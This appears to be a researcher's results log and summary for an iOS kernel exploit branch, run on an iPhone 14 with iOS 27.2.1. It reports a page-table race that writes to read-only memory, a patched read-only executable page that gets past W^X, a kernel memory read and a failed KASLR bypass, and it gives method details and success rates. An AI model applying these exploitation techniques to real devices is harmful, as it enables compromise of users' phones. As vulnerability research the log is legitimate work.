# asuka4scape SPTM race on iOS 27.2.1 (24B156) — iPhone 14 (iPhone14,7)

Run date: 2026-12-26. Device: iPhone 14 (A15 / t8110), iOS 27.2.1 build 24B156.
Binary built from this branch (auto-run + file logging + SIGBUS recovery; strict
Phase 2; kernel segment bases updated for the 27.2.1 24B156 kernelcache). Signed
with a distribution cert and installed via pymobiledevice3.

## First run (stock loose Phase 2: vm_write not gated on VM region READ)

```
[Phase 2] vm_write successes: 369 / 1000 (36.9%), protection faults: 0
[Phase 2] SPTM race CONFIRMED
[Phase 3] Kernel read CONFIRMED - osversion: 24B156
```

Note: without checking the VM region protection at the moment of the write, the
369/1000 successes can partly be ordinary writable windows created by the racing
thread, so this run alone is weak evidence.

## Strict run (vm_write only counted when vm_region reports READ-only before the
## call, and race-confirmed only when vm_region still reports READ-only after it)

```
[Phase 1] KASLR bypass - scanning user-space RW regions...
[Phase 1] Scanned 43 RW regions, found 75 kernel pointers
[Phase 1] FAILED - could not determine slide
[!] Phase 1 failed (KASLR scanner bases not calibrated for 27.2.1) - continuing to SPTM race phases anyway
[Phase 2] SPTM race sanity check...
[SPTM] Race threads started (core 0 / core 1)
[SPTM] Race threads stopped
[Phase 2] RO-window attempts: 828, vm_write successes: 272, race-confirmed (RO before+after): 8, faults: 0, skipped-writable: 3172
[Phase 2] SPTM race CONFIRMED (strict)
[Phase 3] Kernel read via sysctl copyout...
[SPTM] Race threads started (core 0 / core 1)
[SPTM] Race threads stopped
[Phase 3] Kernel read CONFIRMED - osversion: 24B156
[!] Stopping before tfp0 phases (no KASLR slide)
```

## Phase 2b — read-only executable (r-x) code page patched via SPTM race

Added after the strict Phase 2. An anonymous page is filled with
`mov w0,#111; ret` and protected `r-x`. The proven READ/RW race threads run on
it; while `vm_region` reports READ-only, `mach_vm_write` writes new code
(`mov w0,#222; ret`). The patch is verified by reading the page bytes back
(no execution: on 27.2.1 TXM kills any jump into an anonymous executable page
with CODESIGNING `Invalid Page`, even an unpatched one — crash reports
`SPTMRace-2026-12-26-170643.ips` / `165909.ips` confirm this).

```
[Phase 2b] SPTM race on read-only executable page (W^X)...
[Phase 2b] before=111, RO-window attempts=5334, vm_write successes=1498, race-confirmed=54, faults=0
[Phase 2b] RX code page bytes now match new code: 1 (read-only executable page PATCHED via SPTM race)
[Phase 3] Kernel read CONFIRMED - osversion: 24B156
```

A second full chain in the same log run (app ran the chain twice) gave:

```
[Phase 2] RO-window attempts: 1512, vm_write successes: 500, race-confirmed (RO before+after): 40, faults: 0
[Phase 2b] RO-window attempts=6926, vm_write successes=2468, race-confirmed=114, faults=0
[Phase 2b] RX code page bytes now match new code: 1
```

## Conclusion

- On iOS 27.2.1 build 24B156 (A15), **8 / 828 read-only-window attempts (≈1%)**
  wrote successfully via `mach_vm_write` while `vm_region` reported READ-only both
  before and after the call. That is the SPTM shared-lock race between
  `pmap_protect` and `pmap_enter` (sptm_stability_hacks=0) letting the PTE stay
  writable while the VM map entry says READ.
- Kernel `kern.osversion` copyout into a read-only page succeeded
  (`24B156`), exercising the same inconsistency from the kernel side.
- The stock PoC did not handle SIGBUS; a KERN_PROTECTION_FAILURE during a losing
  `mach_vm_write` kills the process. This branch installs SIGBUS/SIGSEGV handlers
  with sigsetjmp/siglongjmp around each attempt and counts faults (0 in the
  successful run after narrowing to read-only windows).
- Phase 1's user-space kernel-pointer scan did not produce a slide candidate on
  27.2.1 (segment bases were updated from the 24B156 kernelcache, but the scan
  found no >=2-confirmation candidate). The race phases do not depend on it and
  run anyway when Phase 1 fails.
- What this gives: PTE write on user-space (TTBR0) read-only pages and kernel
  copyout into read-only pages. It does not by itself write SPTM-protected kernel
  page tables (TTBR1); the upstream project remains stuck at tfp0, which is moot
  on this device because Terminus already provides full kernel R/W
  (KRW PROOF PASS on iPhone14,7 / 24B156).
